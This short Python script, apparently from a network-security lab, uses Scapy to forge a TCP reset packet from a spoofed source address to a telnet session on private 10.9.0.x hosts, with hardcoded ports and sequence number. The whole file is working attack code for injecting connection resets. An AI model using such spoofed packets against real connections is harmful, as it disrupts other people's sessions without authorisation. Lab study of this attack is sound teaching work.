#!/usr/bin/env python3
from scapy.all import *

ip = IP(src="10.9.0.6", dst="10.9.0.7")
tcp = TCP(sport=40292, dport=23, flags="R", seq=2701682050)

pkt = ip/tcp
ls(pkt)
send(pkt, verbose=0)